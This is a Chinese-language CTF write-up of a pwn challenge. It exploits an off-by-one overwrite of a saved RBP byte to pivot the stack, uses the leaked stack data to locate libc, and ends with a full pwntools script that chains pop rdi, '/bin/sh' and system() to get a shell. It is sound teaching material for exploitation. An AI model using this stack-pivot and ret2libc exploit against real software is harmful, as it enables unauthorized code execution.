这个题卡了我好久xwx
原理不复杂,那实践起来就会复杂()

# off by one!!!
用ida分析:
vuln函数:
buf : 1024B
输入大小 : 1025B
write : 1088B
除此以外,main函数会有一个两次的循环,把vuln执行两次
保护只有nx

信息量看起来有点少
我们先来看看栈空间的布局

| 栈底        |
| --------- |
| rip       |
| saved rbp |
| buf(1024) |
| buf(0)    |
对于写入来说,我们只能输入1025B,也就是只有一个字节的溢出到saved rbp
对于输出来说,会多输出64B的内容,也就是8个地址

那只溢出一个byte到saved rbp有什么用呢?   我们来模拟一下溢出后程序会怎么运行:
在读取了我们程序的输入后,buf被填满了.并且篡改了saved rbp的最后一个字节
我将它标记为crbp
然后vuln函数会跳回main,执行leave和ret两个指令,其中leave如下
```asm
mov rsp, rbp
pop rbp
```
第一句这里只是将rsp移到了现在的rbp,清空了buf
第二句会将crbp存进rbp寄存器,这样rbp就被我们修改了
跳转到到外面的main函数,假设这里是第二次调用vuln,下一步吗的main该返回了,依然会执行leave和ret
首先,将rsp指向crbp
在栈顶,也就是rsp=crbp的地方弹出一个地址赋给rbp,rsp-8
**然后从栈顶弹出一个ret过去**
*****
那这里我们篡改的rbp原来在哪里呢?注意,它并不在buf的上面,在哪个地方只是储存它的地址
回顾一下典型的函数序言
```asm
push rbp
mov rbp, rsp
sub rsp, 0x20
```
可以看到,每次新建立的栈帧都在上一个rbp的下面
所以在这里,上一个栈帧是在main的开头建立的,它应该在main的buf上面
******
具体有些什么,不是溢出了8个地址吗,我们先输出出来看看

``` 
1025: 0x7ffcde342de0 //saved rbp = main的rbp
1033: 0x401240 // rip
1041: 0x7ffcde342ed0 //缓冲区
1049: 0x0   //缓冲区
1057: 0x0   //main 的 saved rbp,也就是main的rbp指向的地方
1065: 0x7c3a0d5ca083 //__libc_start_main+243
1073: 0x200000061
1081: 0x7ffcde342ed8
```
可以以注意到,每次的输出是不一样的,说明栈的地址随机

用gdb可以看到,1065是`__libc_start_main+243`的地址:在调用了libc库的程序中,main函数会由这个函数调用,**同时我们可以用它来推出libc基址**
同时我们也可以看到main函数在函数序言里开辟了0x10=16Bbuf,所以能知道1057就是rbp

>[!important]
>另一个需要注意的点是,为什么main的saved rbp就是vuln的saed rbp所指向的地方:
>在函数进行调用的时候,被调用的函数会将旧的rbp保存,然后将rbp移到rsp,然后才会在下面储存局部变量
>基于这样,**被调用者保存的 RBP 所指向的内存地址，就是调用者保存的 RBP 所在的地址。** 栈是一层一层的向下走的

# 思路
所以总结一下上面的信息
1. 栈可以溢出一个字节到vuln的saved rbp的最后一位,这个rbp会在main函数返回执行leave和ret的时候把栈移到我们改动后的位置
2. 函数会多输出64字节的内容,其中我们可能会需要的是没有被修改的rbp还有调用main函数的`__libc_start_main+243`的rip

思路就顺理成章了,通过修改rbp,将main返回时的栈向下移动到buf,随后可以ret跳转到构造的rop链
*****
其中需要处理一些细节
1. 怎么处理每次的saved rbp是随机的?
    程序会泄露出来每次的rbp,由于只能改一个字节(16进制的两位),也就是最多2^8=255,这是最理想的情况--地址后两位是ff, 我们要做的是把后面两位尽可能的减小:改成00. 然后通过泄露的原始rbp就可以推算出新rbp在buf里面的相对位置,为后面要溢出多少做准备
2. 具体计算rbp相关?
    首先需要拿到泄露出来的原始rbp,然后将后两位改成00,这里我们使用位运算:`newrbp = rbp & ~0xff`使用0xff的反(后面全为0),再和原来的取和运算全部置0
    
    然后需要计算newrbp在buf里面的相对位置,也就是要计算出后面要在buf里面的填充量:
    前面说过了,拿到的rbp不是恰好在buf上面,而是在更上面main的savedrbp的位置,所以说中间空了4个地址=0x20
    所以`startindex = newrbp - bufstart = newrbp - (rbp-0x20-0x400)` 
3. 怎么拿到syscall或者system函数
    在用工具搜寻一番后,没有找到程序里有现成的函数,那只能走libc这条路了,
    对于libc泄露,虽然我们也可以走ret2plt的老路(调用puts函数输出譬如puts在got表里面存的值,在ret回到main),但是因为这里泄露的东西足够多,多到把`__libc_start_main+243`的地址都泄露出来了,你那我们就直接用它就能推出libc基址

# payload
细节处理完了就可以写脚本了

```python
from pwn import *

p = process([
    './ld-2.31.so',
    '--library-path',
    '.',
    './vuln'
])
#p = remote('forward.vidar.club',32361)
libc = ELF("./libc-2.31.so")

poprdi = 0x00000000004012c3
ret = 0x0000000000401250


#p1 泄露
test = b'a'*1024
p.recvline()
p.recvline()
p.send(test)
p.recvline()
data = p.recvn(1088)
data = data[1024:]
result = []
for i in range(0, 64, 8):
    chunk = data[i:i+8]
    result.append(u64(chunk))
savedrbp = result[0]
savedrip = result[5]

lowrbp1 = savedrbp & 0xff
newrbp = savedrbp - lowrbp1
startindex = newrbp-(savedrbp-0x20-1024)

libc_start_main = savedrip - 243
libc_base = libc_start_main - libc.symbols['__libc_start_main']
libc_system = libc_base + libc.sym['system']
binsh_addr = libc_base+ next(libc.search(b"/bin/sh"))

#p2 篡改main rbp
payload = flat(
    b'a'*startindex,
    b'a'*8,#main返回时pop rbp
    p64(poprdi),
    p64(binsh_addr),
    p64(ret),
    p64(libc_system),
)
payload = payload.ljust(1024, b'a') + b'\x00'#将字符串左对齐,在右侧填充对应字符

p.recvline()
p.recvline()
p.send(payload)
p.interactive()
```
依然是要记得ret对齐一下
还有后面p2的payload,使用了str的`ljust`方法:将字符串**左对齐**,也就是将字符串放在最左边,右边填充对应的字符,帮我们省去了一点计算
>[!tip]
>str的对齐: 
>ljust：内容靠左，右边填充
>rjust：内容靠右，左边填充
>center：内容居中，两边填充

成功拿到shell!!(但是这里有概率会失败,因为可能随机rbp的后两位太小,导致改成0x00后到不了buf区或者即使到了buf也塞不下payload,多试试就好了,ai说成功的几率大概是70%左右)▰ω▰

>[!note]-
>排查了好久的一个问题,程序一直跑不通
>最后发现是我在计算startindex的时候把要减的buf长度1024写成了0x1024....
>关键是这个笨笨的ds还检查不出来(꒪⌓꒪)



